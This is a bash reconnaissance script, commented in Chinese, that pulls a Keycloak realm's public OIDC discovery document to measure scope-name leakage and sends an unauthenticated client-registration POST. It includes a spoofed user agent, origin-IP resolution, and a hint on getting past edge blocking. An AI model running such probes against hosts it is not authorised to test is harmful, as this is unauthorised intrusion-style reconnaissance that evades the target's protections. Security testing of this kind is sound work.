#!/usr/bin/env bash
# Keycloak OIDC discovery 未授权 → scope 拓扑泄露 取证脚本
# 用法: ./kc_discovery_leak.sh <REALM> <HOST> [IP]
set -u
R="${1:?realm}"; H="${2:?host}"; IP="${3:-}"
RES=""
[ -n "$IP" ] && RES="--resolve $H:443:$IP"
URL="https://$H/auth/realms/$R/.well-known/openid-configuration"

echo "[*] $URL"
code=$(curl -sk --noproxy '*' --http1.1 $RES -A 'Mozilla/5.0' \
        -o oidc.json -w '%{http_code}' "$URL")
size=$(wc -c < oidc.json)
echo "[*] HTTP $code  size=$size"
case "$code" in
  200) ;;
  403) echo "[-] 被边缘策略拦（看正文是否 ASM 短语），换 realm 再试"; head -c 300 oidc.json; exit 0;;
  404) echo "[-] realm 不存在"; exit 0;;
  *)   echo "[-] 非预期状态"; head -c 300 oidc.json; exit 0;;
esac

python3 - <<'EOF'
import json, collections
d = json.load(open('oidc.json'))
s = d.get('scopes_supported', [])
print('issuer      :', d.get('issuer'))
print('content-len :', len(json.dumps(d)))
print('scopes total:', len(s))
for suf in ('_escrita', '_leitura', '_exclusao', '_exclusão', '_read', '_write'):
    n = sum(x.endswith(suf) for x in s)
    if n: print('  %-10s %d' % (suf, n))
systems = sorted({x.split('_')[0] for x in s if '_' in x})
print('system prefixes(%d):' % len(systems), ', '.join(systems[:40]))
for k in ('token_endpoint','registration_endpoint','device_authorization_endpoint',
          'backchannel_authentication_endpoint','mtls_endpoint_aliases',
          'grant_types_supported'):
    if k in d: print(k, '=', d[k])
# 判定：真实内部系统命名 vs 标准占位 scope
std = {'openid','profile','email','offline_access','address','phone','roles','microprofile-jwt','acr','web-origins','basic','organization'}
biz = [x for x in s if x not in std]
print('biz-like scopes:', len(biz), '=> 泄露' if len(biz) > 20 else '=> 不构成泄露')
EOF

echo "[*] DCR 探测（无副作用）"
curl -sk --noproxy '*' -i -X POST \
  "https://$H/auth/realms/$R/clients-registrations/openid-connect" \
  -H 'Content-Type: application/json' \
  -d '{"client_name":"probe","redirect_uris":["https://example.com/cb"]}' | head -20